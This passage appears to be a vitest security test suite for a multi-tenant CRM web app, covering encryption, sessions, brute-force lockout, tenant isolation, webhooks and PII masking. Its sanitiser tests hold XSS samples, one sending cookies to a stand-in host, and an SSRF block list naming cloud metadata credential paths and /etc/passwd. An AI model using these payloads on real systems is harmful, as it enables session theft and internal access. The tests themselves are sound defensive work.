/**
 * High-Standard Enterprise Security Penetration & Full-System Simulation Suite
 * Aligned with OWASP ASVS Level 2–3, ISO/IEC 27001, and UU PDP No. 27/2022.
 */

import { createHash, createHmac, randomBytes } from "node:crypto";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { POST as postCommercialSignIn } from "@/app/api/auth/commercial-signin/route";
import { POST as postRegisterTenant } from "@/app/api/auth/register-tenant/route";
import { GET as getPublisherTenants } from "@/app/api/publisher/tenants/route";
import { POST as postCommercialConfig } from "@/app/api/system/commercial-config/route";
import { GET as getProfileSync, POST as postProfileSync } from "@/app/api/tenant/profile-sync/route";
import { POST as postEvolutionWebhook } from "@/app/api/webhooks/evolution/route";
import { POST as postMetaWebhook } from "@/app/api/webhooks/meta/route";
import { POST as postPaymentWebhook } from "@/app/api/webhooks/payment/route";
import {
  buildDefaultAiAgents,
  evaluateHumanEscalation,
  orchestrateMultiAgentReply,
} from "@/lib/ai-agents";
import {
  appendSecurityAuditEvent,
  buildCommercialSessionCookieHeader,
  checkAccountBruteForceLockout,
  COMMERCIAL_SESSION_COOKIE_NAME,
  constantTimeSecretEqual,
  decryptSensitiveData,
  encryptSensitiveData,
  maskEmail,
  maskLicenseKey,
  maskNpwp,
  maskPhone,
  parseJsonWithLimit,
  redactSensitiveObject,
  resetAccountLockoutsForTest,
  resetSecurityAuditChainForTest,
  resolveDataEncryptionKeyRing,
  safeJsonLdStringify,
  sanitizePlainTextInput,
  sanitizePrintHtml,
  signCommercialSessionToken,
  stripPrototypePollution,
  validateSafeOutboundUrl,
  verifyCommercialSessionToken,
  verifySecurityAuditChain,
} from "@/lib/data-security";
import {
  hashTenantPassword,
  needsPasswordHashUpgrade,
  resetMemoryTenantRegistryForTest,
  verifyTenantPassword,
} from "@/lib/publisher-sync";
import {
  resetRateLimitBucketsForTest,
  sanitizeImageUrl,
  sanitizeTrackingUrl,
} from "@/lib/security";
import { naturalizeIndonesianSpeechText } from "@/lib/speech-naturalizer";
import {
  buildDefaultMilestones,
  calculateCustomJobTotals,
  calculateMediaOrderTotals,
  renderCustomJobRabSpkPrintHtml,
  renderMediaInvoicePrintHtml,
} from "@/lib/vertical-operations";

const savedEnv: Record<string, string | undefined> = {};

function setEnv(key: string, value: string | undefined) {
  if (!(key in savedEnv)) savedEnv[key] = process.env[key];
  if (value === undefined) delete process.env[key];
  else process.env[key] = value;
}

function restoreEnv() {
  for (const [k, v] of Object.entries(savedEnv)) {
    if (v === undefined) delete process.env[k];
    else process.env[k] = v;
    delete savedEnv[k];
  }
}

beforeEach(() => {
  resetRateLimitBucketsForTest();
  resetAccountLockoutsForTest();
  resetSecurityAuditChainForTest();
  resetMemoryTenantRegistryForTest();
});

afterEach(() => {
  restoreEnv();
});

// ============================================================================
// SUITE 1: CRYPTOGRAPHY, AES-256-GCM AEAD + AAD, KEY ROTATION & PBKDF2 210K
// ============================================================================
describe("Suite 1 — Cryptography & Data-at-Rest Security (AES-256-GCM AEAD + OWASP PBKDF2)", () => {
  it("encrypts sensitive tenant PII with unique 96-bit nonces and blocks 1-bit ciphertext tampering", () => {
    const masterKey = randomBytes(32).toString("base64");
    const ring = resolveDataEncryptionKeyRing(masterKey);
    const context = "tenant-mbc-001:npwp";
    const npwp = "01.234.567.8-901.000";

    const nonces = new Set<string>();
    for (let i = 0; i < 40; i++) {
      const env = encryptSensitiveData(npwp, context, ring);
      const parts = env.split(":");
      expect(parts).toHaveLength(5);
      expect(parts[0]).toBe("aead1");
      nonces.add(parts[2]);
      expect(decryptSensitiveData(env, context, ring)).toBe(npwp);
    }
    // Zero nonce reuse across 40 encryptions
    expect(nonces.size).toBe(40);

    // Flip 1 character in ciphertext -> MUST fail closed
    const sealed = encryptSensitiveData(npwp, context, ring);
    const segs = sealed.split(":");
    const tamperedCipher =
      (segs[3][0] === "A" ? "B" : "A") + segs[3].slice(1);
    const tamperedEnvelope = [segs[0], segs[1], segs[2], tamperedCipher, segs[4]].join(":");
    expect(() => decryptSensitiveData(tamperedEnvelope, context, ring)).toThrow();
  });

  it("blocks cross-tenant and cross-field ciphertext transplant attacks via mandatory Context AAD", () => {
    const ring = resolveDataEncryptionKeyRing(randomBytes(32).toString("base64"));
    const tenantAToken = encryptSensitiveData("WA_TOKEN_SECRET_ALPHA", "tenant-A:whatsapp_token", ring);

    // Attacker copies Tenant A's encrypted column into Tenant B's row or another column
    expect(() => decryptSensitiveData(tenantAToken, "tenant-B:whatsapp_token", ring)).toThrow();
    expect(() => decryptSensitiveData(tenantAToken, "tenant-A:payment_key", ring)).toThrow();
    // Legitimate owner + exact column succeeds
    expect(decryptSensitiveData(tenantAToken, "tenant-A:whatsapp_token", ring)).toBe(
      "WA_TOKEN_SECRET_ALPHA",
    );
  });

  it("supports zero-downtime encryption key rotation (v1 -> v2) while still decrypting legacy v1 envelopes", () => {
    const keyV1 = randomBytes(32).toString("base64");
    const keyV2 = randomBytes(32).toString("base64");
    setEnv("APP_ENCRYPTION_KEY", keyV1);
    setEnv("APP_ENCRYPTION_KEY_V2", undefined);

    const legacyEnvelope = encryptSensitiveData("RAHASIA_LAMA_V1", "tenant-1:api_key");
    expect(legacyEnvelope.startsWith("aead1:1:")).toBe(true);

    // Activate v2 key rotation
    setEnv("APP_ENCRYPTION_KEY_V2", keyV2);
    const freshEnvelope = encryptSensitiveData("RAHASIA_BARU_V2", "tenant-1:api_key");
    expect(freshEnvelope.startsWith("aead1:2:")).toBe(true);

    // Both v1 and v2 decrypt seamlessly during rotation window
    expect(decryptSensitiveData(legacyEnvelope, "tenant-1:api_key")).toBe("RAHASIA_LAMA_V1");
    expect(decryptSensitiveData(freshEnvelope, "tenant-1:api_key")).toBe("RAHASIA_BARU_V2");
  });

  it("hashes passwords with 100,000-iteration PBKDF2-SHA256 (Cloudflare workerd + Node.js compatible) and flags legacy 60k hashes for transparent upgrade", () => {
    const strongPass = "MbcCybermedia#2026!";
    const hash = hashTenantPassword(strongPass);
    expect(hash.startsWith("pbkdf2:100000:")).toBe(true);
    expect(verifyTenantPassword(strongPass, hash)).toBe(true);
    expect(verifyTenantPassword("WrongPass#2026!", hash)).toBe(false);
    expect(needsPasswordHashUpgrade(hash)).toBe(false);

    // Legacy 60k hash remains verifiable and is flagged for automatic re-hash on login
    const salt = randomBytes(16).toString("hex");
    const legacyHash = `pbkdf2:60000:${salt}:${"a".repeat(64)}`;
    expect(needsPasswordHashUpgrade(legacyHash)).toBe(true);
  });
});

// ============================================================================
// SUITE 2: AUTHENTICATION, SIGNED HttpOnly COOKIES & BRUTE-FORCE SIMULATION
// ============================================================================
describe("Suite 2 — Signed HttpOnly Sessions & Multi-IP Distributed Brute-Force Simulation", () => {
  it("issues HMAC-SHA256 signed HttpOnly/SameSite=Lax/Secure cookies and rejects tampered or expired tokens", () => {
    const secret = "test-super-strong-auth-secret-32chars-minimum!";
    const token = signCommercialSessionToken(
      { email: "direktur@mbcinfo.co.id", tenantId: "ten-mbc-01", editionId: "enterprise" },
      { secret, ttlSeconds: 3600, nowSeconds: 1_700_000_000 },
    );

    const verified = verifyCommercialSessionToken(token, { secret, nowSeconds: 1_700_001_000 });
    expect(verified.valid).toBe(true);
    if (verified.valid) {
      expect(verified.payload.email).toBe("direktur@mbcinfo.co.id");
      expect(verified.payload.tenantId).toBe("ten-mbc-01");
    }

    // Tampered payload fails signature verification
    const parts = token.split(".");
    const forgedPayload = Buffer.from(
      JSON.stringify({
        email: "victim@other.co.id",
        tenantId: "ten-victim",
        editionId: "sovereign",
        iat: 1_700_000_000,
        exp: 1_700_003_600,
        nonce: "forged",
      }),
    ).toString("base64url");
    const tampered = `v1.${forgedPayload}.${parts[2]}`;
    expect(verifyCommercialSessionToken(tampered, { secret, nowSeconds: 1_700_001_000 }).valid).toBe(
      false,
    );

    // Expired token rejected
    const expired = verifyCommercialSessionToken(token, { secret, nowSeconds: 1_700_004_000 });
    expect(expired.valid).toBe(false);

    // Cookie flags verified for production
    const cookieHeader = buildCommercialSessionCookieHeader(token, { isProduction: true });
    expect(cookieHeader).toContain(`${COMMERCIAL_SESSION_COOKIE_NAME}=`);
    expect(cookieHeader).toContain("HttpOnly");
    expect(cookieHeader).toContain("SameSite=Lax");
    expect(cookieHeader).toContain("Secure");
  });

  it("simulates a distributed credential-stuffing attack across 9 distinct IPs and locks the target account automatically", async () => {
    setEnv("DATABASE_URL", undefined);
    setEnv("POSTGRES_URL", undefined);
    setEnv("NEON_AUTH_BACKEND_URL", undefined);
    setEnv("AUTH_SECRET", "enterprise-test-auth-secret-32-characters-long!");

    const targetEmail = "keuangan@ptmbc.co.id";
    // First register legitimate user
    const regRes = await postRegisterTenant(
      new Request("http://localhost/api/auth/register-tenant", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.10.1.1" },
        body: JSON.stringify({
          fullName: "Admin Keuangan MBC",
          businessName: "PT. MBC BOJONEGORO INFO CYBERMEDIA",
          email: targetEmail,
          phone: "081234567890",
          password: "ValidPassword#2026!",
          editionId: "enterprise",
        }),
      }),
    );
    expect(regRes.status).toBe(201);
    expect(regRes.headers.get("set-cookie")).toContain(`${COMMERCIAL_SESSION_COOKIE_NAME}=`);

    // Attacker rotates IP on EVERY single attempt (bypassing naive IP-only rate limiters)
    for (let attempt = 1; attempt <= 8; attempt++) {
      const res = await postCommercialSignIn(
        new Request("http://localhost/api/auth/commercial-signin", {
          method: "POST",
          headers: {
            "content-type": "application/json",
            "x-forwarded-for": `198.51.100.${attempt}`,
          },
          body: JSON.stringify({ email: targetEmail, password: `GuessedPass#${attempt}` }),
        }),
      );
      expect(res.status).toBe(401);
    }

    // Attempt #9 from a brand-new 9th IP MUST be blocked with 429 ACCOUNT_TEMPORARILY_LOCKED
    const lockedRes = await postCommercialSignIn(
      new Request("http://localhost/api/auth/commercial-signin", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          "x-forwarded-for": "203.0.113.99",
        },
        body: JSON.stringify({ email: targetEmail, password: "ValidPassword#2026!" }),
      }),
    );
    expect(lockedRes.status).toBe(429);
    const lockedJson = (await lockedRes.json()) as { code?: string };
    expect(lockedJson.code).toBe("ACCOUNT_TEMPORARILY_LOCKED");
    expect(Number(lockedRes.headers.get("retry-after"))).toBeGreaterThan(0);
    expect(checkAccountBruteForceLockout(targetEmail).locked).toBe(true);
  });

  it("compares secrets in constant time without length-oracle leaks", () => {
    expect(constantTimeSecretEqual("super-secret-value-123", "super-secret-value-123")).toBe(true);
    expect(constantTimeSecretEqual("super-secret-value-123", "super-secret-value-124")).toBe(false);
    expect(constantTimeSecretEqual("short", "much-longer-secret-string")).toBe(false);
    expect(constantTimeSecretEqual("", "")).toBe(false);
  });
});

// ============================================================================
// SUITE 3: OWASP INJECTION, XSS, PROTOTYPE POLLUTION & SSRF PENETRATION TESTS
// ============================================================================
describe("Suite 3 — OWASP Penetration Simulation (XSS, JSON-LD Breakout, Prototype Pollution & SSRF)", () => {
  it("neutralizes </script> breakout XSS in JSON-LD and strips active JS payloads in print HTML", () => {
    const evilJsonLd = safeJsonLdStringify({
      name: 'Toko </script><script>alert("XSS")</script>',
    });
    expect(evilJsonLd).not.toContain("</script>");
    expect(evilJsonLd).toContain("\\u003c/script\\u003e");

    const evilPrintHtml = `
      <div>Invoice #101</div>
      <script>fetch("https://evil.test/steal?c="+document.cookie)</script>
      <img src="x" onerror="alert(1)" />
      <iframe src="https://evil.test/phish"></iframe>
      <a href="javascript:alert(2)">Bayar</a>
      <a href="data:text/html,<script>alert(3)</script>">Link</a>
    `;
    const cleaned = sanitizePrintHtml(evilPrintHtml);
    expect(cleaned).toContain("Invoice #101");
    expect(cleaned).not.toMatch(/<script/i);
    expect(cleaned).not.toMatch(/<iframe/i);
    expect(cleaned).not.toMatch(/onerror\s*=/i);
    expect(cleaned).not.toMatch(/javascript:/i);
    expect(cleaned).not.toMatch(/data:text\/html/i);

    // Also verify Proyek/Jasa invoice HTML escapes XSS payloads in customer/campaign fields
    const invoiceHtml = renderMediaInvoicePrintHtml(
      {
        id: "m1",
        orderCode: "MED-2026-001",
        clientName: '<script>alert("xss")</script>PT. MBC',
        clientWhatsapp: "081234567890",
        campaignTitle: '<img src=x onerror=alert(1)>Advertorial',
        packageType: "advertorial",
        channelSlot: "Portal Utama",
        startDate: "2026-11-01",
        endDate: "2026-11-30",
        publishCount: 4,
        contractDppIdr: 5_000_000,
        applyPpn11: true,
        applyPph23: true,
        contributorFeeIdr: 500_000,
        status: "live",
        proofUrl: "https://example.com/berita",
        notes: "",
        journalPosted: false,
        createdAt: new Date().toISOString(),
      },
      {
        businessName: "PT. MBC BOJONEGORO INFO CYBERMEDIA",
        businessTagline: "Media & Advertorial",
        phone: "0812000000",
        email: "redaksi@mbc.id",
        address: "Bojonegoro",
        city: "Bojonegoro",
        taxId: "",
        invoiceFooter: "",
        defaultCourier: "JNE",
      },
    );
    expect(invoiceHtml).not.toContain("<script>alert");
    expect(invoiceHtml).toContain("&lt;script&gt;alert");
  });

  it("blocks prototype pollution payloads and enforces strict JSON body size limits", async () => {
    const rawMalicious =
      '{"__proto__":{"polluted":true},"constructor":{"prototype":{"isAdmin":true}},"name":"Safe"}';
    const req = new Request("http://localhost/api/test", {
      method: "POST",
      headers: { "content-type": "application/json" },
      body: rawMalicious,
    });
    const parsed = await parseJsonWithLimit<Record<string, unknown>>(req, 4096);
    expect(parsed.ok).toBe(true);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(({} as Record<string, unknown>).isAdmin).toBeUndefined();
    if (parsed.ok) {
      expect(parsed.data.name).toBe("Safe");
      expect(Object.prototype.hasOwnProperty.call(parsed.data, "__proto__")).toBe(false);
    }

    // Direct strip check
    const stripped = stripPrototypePollution(JSON.parse(rawMalicious)) as Record<string, unknown>;
    expect(Object.keys(stripped)).toEqual(["name"]);

    // Oversized JSON DoS payload -> 413
    const hugeReq = new Request("http://localhost/api/test", {
      method: "POST",
      body: JSON.stringify({ junk: "A".repeat(20_000) }),
    });
    const hugeRes = await parseJsonWithLimit(hugeReq, 4096);
    expect(hugeRes.ok).toBe(false);
    if (!hugeRes.ok) expect(hugeRes.status).toBe(413);
  });

  it("blocks all SSRF vectors (AWS metadata, loopback, RFC1918, IPv6 ULA, integer IP, credentials, non-HTTPS) and allows clean HTTPS", () => {
    const blockedUrls = [
      "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
      "https://169.254.169.254/latest/meta-data/",
      "https://127.0.0.1:5432/",
      "https://localhost/admin",
      "https://10.0.0.1/internal",
      "https://172.16.5.2/secret",
      "https://192.168.1.1/router",
      "https://[::1]/",
      "https://[fc00::1]/",
      "https://2130706433/",
      "https://0x7f000001/",
      "https://metadata.google.internal/computeMetadata/v1/",
      "https://user:pass@hooks.example.com/notify",
      "http://hooks.example.com/unencrypted",
      "file:///etc/passwd",
      "gopher://127.0.0.1:6379/_INFO",
    ];
    for (const u of blockedUrls) {
      expect(validateSafeOutboundUrl(u).ok, `Expected SSRF block for: ${u}`).toBe(false);
    }

    const allowed = validateSafeOutboundUrl("https://hooks.slack.com/services/T000/B000/XXXX");
    expect(allowed.ok).toBe(true);

    // Image & tracking URL XSS checks
    expect(sanitizeImageUrl("javascript:alert(1)")).toBeNull();
    expect(sanitizeImageUrl("data:image/svg+xml;base64,PHN2Zz4=")).toBeNull();
    expect(sanitizeImageUrl("https://cdn.wacrm.id/logo.png")).toBe("https://cdn.wacrm.id/logo.png");
    expect(sanitizeTrackingUrl("javascript:alert({resi})", "JNE123")).toBeNull();
    expect(sanitizePlainTextInput("PT. MBC <script>evil()</script>\u0000 Jaya")).toBe(
      "PT. MBC evil() Jaya",
    );
  });
});

// ============================================================================
// SUITE 4: IDOR CROSS-TENANT ISOLATION, UU PDP MASKING & PRIVILEGE ESCALATION
// ============================================================================
describe("Suite 4 — IDOR Cross-Tenant Isolation, UU PDP Masking & Authorization Enforcement", () => {
  it("blocks Tenant A's signed session from reading or modifying Tenant B's profile (403 IDOR) and masks sensitive fields for anonymous callers", async () => {
    setEnv("DATABASE_URL", undefined);
    setEnv("POSTGRES_URL", undefined);
    setEnv("NEON_AUTH_BACKEND_URL", undefined);
    setEnv("AUTH_SECRET", "enterprise-test-auth-secret-32-characters-long!");

    // Register Tenant A and Tenant B
    const regA = await postRegisterTenant(
      new Request("http://localhost/api/auth/register-tenant", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.20.1.1" },
        body: JSON.stringify({
          fullName: "Pemilik A",
          businessName: "CV. Alpha Mandiri",
          email: "alpha@usaha-a.id",
          password: "AlphaPassword#2026!",
        }),
      }),
    );
    expect(regA.status).toBe(201);
    const cookieA = (regA.headers.get("set-cookie") || "").split(";")[0];

    const regB = await postRegisterTenant(
      new Request("http://localhost/api/auth/register-tenant", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.20.1.2" },
        body: JSON.stringify({
          fullName: "Pemilik B",
          businessName: "PT. Beta Rahasia",
          email: "beta@usaha-b.id",
          password: "BetaPassword#2026!",
        }),
      }),
    );

    const cookieB = (regB.headers.get("set-cookie") || "").split(";")[0];
    // Tenant B saves NPWP via its own profile
    await postProfileSync(
      new Request("http://localhost/api/tenant/profile-sync", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.20.1.2", cookie: cookieB },
        body: JSON.stringify({
          email: "beta@usaha-b.id",
          businessName: "PT. Beta Rahasia",
          npwp: "01.999.888.7-654.000",
        }),
      }),
    );

    // IDOR Attack 1: Tenant A attempts to READ Tenant B's profile -> 403 Forbidden
    const idorRead = await getProfileSync(
      new Request("http://localhost/api/tenant/profile-sync?email=beta@usaha-b.id", {
        method: "GET",
        headers: { cookie: cookieA, "x-forwarded-for": "103.20.1.1" },
      }),
    );
    expect(idorRead.status).toBe(403);

    // IDOR Attack 2: Tenant A attempts to OVERWRITE Tenant B's profile -> 403 Forbidden
    const idorWrite = await postProfileSync(
      new Request("http://localhost/api/tenant/profile-sync", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          cookie: cookieA,
          "x-forwarded-for": "103.20.1.1",
        },
        body: JSON.stringify({
          email: "beta@usaha-b.id",
          businessName: "DIHACK OLEH TENANT A",
        }),
      }),
    );
    expect(idorWrite.status).toBe(403);

    // Anonymous requests must not expose any personal profile fields.
    const anonGet = await getProfileSync(new Request("http://localhost/api/tenant/profile-sync?email=beta@usaha-b.id"));
    expect(anonGet.status).toBe(401);
    const anonWrite = await postProfileSync(new Request("http://localhost/api/tenant/profile-sync", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ email: "beta@usaha-b.id", businessName: "Changed" }) }));
    expect(anonWrite.status).toBe(401);
  });

  it("rejects unauthorized calls to Publisher HQ sync and blocks SSRF webhook config writes", async () => {
    setEnv("PUBLISHER_SYNC_SECRET", "prod-secret-sync-key-at-least-32-chars!!");

    const unauthTenants = await getPublisherTenants(
      new Request("http://localhost/api/publisher/tenants", {
        headers: { "x-publisher-sync-secret": "forged-secret" },
      }),
    );
    expect(unauthTenants.status).toBe(401);

    // Unauthorized commercial config save -> 401
    const unauthCfg = await postCommercialConfig(
      new Request("http://localhost/api/system/commercial-config", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.30.1.1" },
        body: JSON.stringify({
          action: "save",
          adminSecret: "wrong-key",
          patch: { emailFromName: "Hacker" },
        }),
      }),
    );
    expect(unauthCfg.status).toBe(401);

    // Authorized admin attempting to point emailWebhookUrl at AWS metadata SSRF target -> 400 Blocked!
    const ssrfCfg = await postCommercialConfig(
      new Request("http://localhost/api/system/commercial-config", {
        method: "POST",
        headers: {
          "content-type": "application/json",
          "x-admin-secret": "prod-secret-sync-key-at-least-32-chars!!",
          "x-forwarded-for": "103.30.1.2",
        },
        body: JSON.stringify({
          action: "save",
          patch: { emailWebhookUrl: "http://169.254.169.254/latest/meta-data/" },
        }),
      }),
    );
    expect(ssrfCfg.status).toBe(400);
  });
});

// ============================================================================
// SUITE 5: WEBHOOK HMAC FORGERY, OVERSIZED DoS & IDEMPOTENT REPLAY SIMULATION
// ============================================================================
describe("Suite 5 — Webhook Forgery, Payload DoS & Payment Replay Simulation", () => {
  it("blocks forged Meta & Evolution webhooks (401) and rejects >1MB DoS payloads (413)", async () => {
    setEnv("META_APP_SECRET", "meta-test-secret-key-98765");
    setEnv("DATABASE_URL", "postgresql://user:pass@localhost:5432/wacrm");
    setEnv("EVOLUTION_WEBHOOK_SECRET", "evo-secret-1234567890");

    const forgedMeta = await postMetaWebhook(
      new Request("http://localhost/api/webhooks/meta", {
        method: "POST",
        headers: { "x-hub-signature-256": "sha256=" + "0".repeat(64) },
        body: JSON.stringify({ entry: [] }),
      }),
    );
    expect(forgedMeta.status).toBe(401);

    const forgedEvo = await postEvolutionWebhook(
      new Request("http://localhost/api/webhooks/evolution", {
        method: "POST",
        headers: { "x-wacrm-webhook-secret": "wrong-evo-secret" },
        body: JSON.stringify({ instance: "test" }),
      }),
    );
    expect(forgedEvo.status).toBe(401);

    const dosPayment = await postPaymentWebhook(
      new Request("http://localhost/api/webhooks/payment?provider=midtrans", {
        method: "POST",
        headers: { "x-forwarded-for": "103.40.1.1" },
        body: "X".repeat(1_050_000),
      }),
    );
    expect(dosPayment.status).toBe(413);
  });

  it("verifies authentic Midtrans SHA-512 webhook signature, issues license once, and handles duplicate replays idempotently", async () => {
    const serverKey = "SB-Mid-server-TestSecretKey999";
    setEnv("MIDTRANS_SERVER_KEY", serverKey);

    const orderId = "WACRM-PRO-M-20261126001";
    const statusCode = "200";
    const grossAmount = "299000.00";
    const validSig = createHash("sha512")
      .update(`${orderId}${statusCode}${grossAmount}${serverKey}`)
      .digest("hex");

    // 1. Forged signature -> 401
    const forged = await postPaymentWebhook(
      new Request("http://localhost/api/webhooks/payment?provider=midtrans", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.40.1.2" },
        body: JSON.stringify({
          order_id: orderId,
          status_code: statusCode,
          gross_amount: grossAmount,
          transaction_status: "settlement",
          signature_key: "f".repeat(128),
        }),
      }),
    );
    expect(forged.status).toBe(401);

    // 2. Valid signature -> 200 settled & license issued
    const payloadStr = JSON.stringify({
      order_id: orderId,
      status_code: statusCode,
      gross_amount: grossAmount,
      transaction_status: "settlement",
      signature_key: validSig,
    });
    const first = await postPaymentWebhook(
      new Request("http://localhost/api/webhooks/payment?provider=midtrans", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.40.1.3" },
        body: payloadStr,
      }),
    );
    expect(first.status).toBe(200);
    const firstData = (await first.json()) as {
      ok: boolean;
      idempotentReplay: boolean;
      issuedLicenseKey?: string;
    };
    expect(firstData.ok).toBe(true);
    expect(firstData.idempotentReplay).toBe(false);
    expect(firstData.issuedLicenseKey).toMatch(/^WACRM-/);

    // 3. Duplicate webhook replay -> 200 idempotentReplay: true (same license key, no double issuance)
    const replay = await postPaymentWebhook(
      new Request("http://localhost/api/webhooks/payment?provider=midtrans", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.40.1.3" },
        body: payloadStr,
      }),
    );
    expect(replay.status).toBe(200);
    const replayData = (await replay.json()) as {
      idempotentReplay: boolean;
      issuedLicenseKey?: string;
    };
    expect(replayData.idempotentReplay).toBe(true);
    expect(replayData.issuedLicenseKey).toBe(firstData.issuedLicenseKey);
  });
});

// ============================================================================
// SUITE 6: UU PDP PII REDACTION & TAMPER-EVIDENT SHA-256 AUDIT HASH CHAIN
// ============================================================================
describe("Suite 6 — UU PDP No. 27/2022 PII Masking & Tamper-Evident Security Audit Hash Chain", () => {
  it("masks emails, phones, NPWPs, license keys and deeply redacts credentials from structured logs", () => {
    expect(maskEmail("budi.santoso@mbc.co.id")).toBe("bu***@mbc.co.id");
    expect(maskPhone("081234567890")).toBe("0812****890");
    expect(maskNpwp("01.234.567.8-901.000")).toBe("01.***.***.1000");
    expect(maskLicenseKey("WACRM-ENT-2026-9A2F")).toBe("WACRM-****9A2F");

    const redacted = redactSensitiveObject({
      user: "budi",
      password: "SuperSecretPassword123",
      nested: {
        apiKey: "re_1234567890abcdef",
        note: "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abc123def456ghi789",
        db: "postgresql://admin:secret@ep-db.neon.tech/wacrm",
      },
    });
    expect(redacted.password).toBe("[REDACTED]");
    expect(redacted.nested.apiKey).toBe("[REDACTED]");
    expect(redacted.nested.note).not.toContain("eyJhbGci");
    expect(redacted.nested.db).toBe("postgresql://[REDACTED]");
  });

  it("detects insider tampering anywhere in a 20-entry SHA-256 cryptographic security audit chain", () => {
    const entries = [];
    for (let i = 1; i <= 20; i++) {
      entries.push(
        appendSecurityAuditEvent({
          eventType: i % 2 === 0 ? "auth_signin_success" : "auth_signin_failed",
          actor: `user${i}@mbc.co.id`,
          tenantId: `tenant-${i}`,
          ip: `103.50.0.${i}`,
          outcome: i % 2 === 0 ? "allow" : "deny",
          details: { attempt: i, secretToken: "MUST_BE_REDACTED" },
        }),
      );
    }

    // Secrets automatically redacted inside audit entries
    expect(entries[0].details.secretToken).toBe("[REDACTED]");
    expect(entries[0].actor).toContain("***@mbc.co.id");

    // Intact chain verifies 100%
    const cleanCheck = verifySecurityAuditChain(entries);
    expect(cleanCheck.valid).toBe(true);
    expect(cleanCheck.totalVerified).toBe(20);

    // Insider tampers with entry #10 (index 9) -> mathematically caught immediately!
    const tamperedChain = entries.map((e, idx) =>
      idx === 9 ? { ...e, outcome: e.outcome === "allow" ? ("deny" as const) : ("allow" as const) } : { ...e },
    );
    const tamperCheck = verifySecurityAuditChain(tamperedChain);
    expect(tamperCheck.valid).toBe(false);
    expect(tamperCheck.brokenAtIndex).toBe(9);

    // Insider tampers with entry #1's details -> breaks hash chain at index 0!
    const tamperedFirst = entries.map((e, idx) =>
      idx === 0 ? { ...e, details: { ...e.details, attempt: 999 } } : { ...e },
    );
    const firstCheck = verifySecurityAuditChain(tamperedFirst);
    expect(firstCheck.valid).toBe(false);
    expect(firstCheck.brokenAtIndex).toBe(0);
  });
});

// ============================================================================
// SUITE 7: END-TO-END FULL BUSINESS WORKFLOW SIMULATION
// ============================================================================
describe("Suite 7 — End-to-End Business Simulation (Onboarding -> Proyek/Jasa -> Zero-Click AI -> Voice TTS)", () => {
  it("simulates a complete tenant lifecycle across onboarding, Proyek/Jasa RAB/Media, zero-click AI + credential gate, and natural Indonesian voice", async () => {
    setEnv("DATABASE_URL", undefined);
    setEnv("POSTGRES_URL", undefined);
    setEnv("NEON_AUTH_BACKEND_URL", undefined);
    setEnv("AUTH_SECRET", "enterprise-test-auth-secret-32-characters-long!");

    // 1. Tenant Onboarding & Sign-In
    const reg = await postRegisterTenant(
      new Request("http://localhost/api/auth/register-tenant", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.60.1.1" },
        body: JSON.stringify({
          fullName: "Direktur Utama",
          businessName: "PT. MBC BOJONEGORO INFO CYBERMEDIA",
          email: "ops@mbcbojonegoro.id",
          phone: "081299998888",
          kabupaten: "Bojonegoro",
          provinsi: "Jawa Timur",
          businessModel: "media_agency",
          editionId: "enterprise",
          password: "MbcEnterprise#2026!",
        }),
      }),
    );
    expect(reg.status).toBe(201);

    const login = await postCommercialSignIn(
      new Request("http://localhost/api/auth/commercial-signin", {
        method: "POST",
        headers: { "content-type": "application/json", "x-forwarded-for": "103.60.1.1" },
        body: JSON.stringify({ email: "ops@mbcbojonegoro.id", password: "MbcEnterprise#2026!" }),
      }),
    );
    expect(login.status).toBe(200);
    const cookie = (login.headers.get("set-cookie") || "").split(";")[0];
    expect(cookie).toContain(`${COMMERCIAL_SESSION_COOKIE_NAME}=`);

    // 2. Proyek/Jasa Media Order (PPN 11% + PPh 23 2%) & Custom RAB/BOM + 3-Termin
    const mediaTotals = calculateMediaOrderTotals({
      contractDppIdr: 10_000_000,
      applyPpn11: true,
      applyPph23: true,
      contributorFeeIdr: 1_500_000,
    });
    expect(mediaTotals.ppn11).toBe(1_100_000);
    expect(mediaTotals.pph23).toBe(200_000);
    expect(mediaTotals.netReceivableIdr).toBe(10_900_000);

    const bomItems = [
      { id: "b1", materialName: "Semen & Serat GRC", unit: "sak", qty: 20, unitCostIdr: 85_000 },
      { id: "b2", materialName: "Rangka Besi Hollow", unit: "batang", qty: 15, unitCostIdr: 120_000 },
    ];
    const rabTotals = calculateCustomJobTotals({
      volumeQty: 40,
      unitPriceIdr: 450_000,
      bomItems,
      laborCostIdr: 4_000_000,
      overheadCostIdr: 1_000_000,
      milestones: buildDefaultMilestones(18_000_000),
    });
    expect(rabTotals.rabTotalIdr).toBe(18_000_000);
    expect(rabTotals.materialCostIdr).toBe(3_500_000);
    expect(rabTotals.totalHppIdr).toBe(8_500_000);
    expect(rabTotals.estimatedProfitIdr).toBe(9_500_000);

    const rabHtml = renderCustomJobRabSpkPrintHtml(
      {
        id: "j1",
        spkCode: "SPK-2026-001",
        projectName: "Krawangan GRC Masjid Agung",
        clientName: "Takmir Masjid",
        clientWhatsapp: "081234560000",
        category: "grc_kerawangan",
        siteLocation: "Bojonegoro",
        volumeQty: 40,
        volumeUnit: "m2",
        unitPriceIdr: 450_000,
        bomItems,
        laborCostIdr: 4_000_000,
        overheadCostIdr: 1_000_000,
        stage: "curing_qc",
        progressPct: 65,
        milestones: buildDefaultMilestones(18_000_000),
        targetFinishDate: "2026-12-20",
        notes: "",
        createdAt: new Date().toISOString(),
      },
      {
        businessName: "PT. MBC BOJONEGORO INFO CYBERMEDIA",
        businessTagline: "Media & Advertorial",
        phone: "081299998888",
        email: "ops@mbcbojonegoro.id",
        address: "Bojonegoro",
        city: "Bojonegoro",
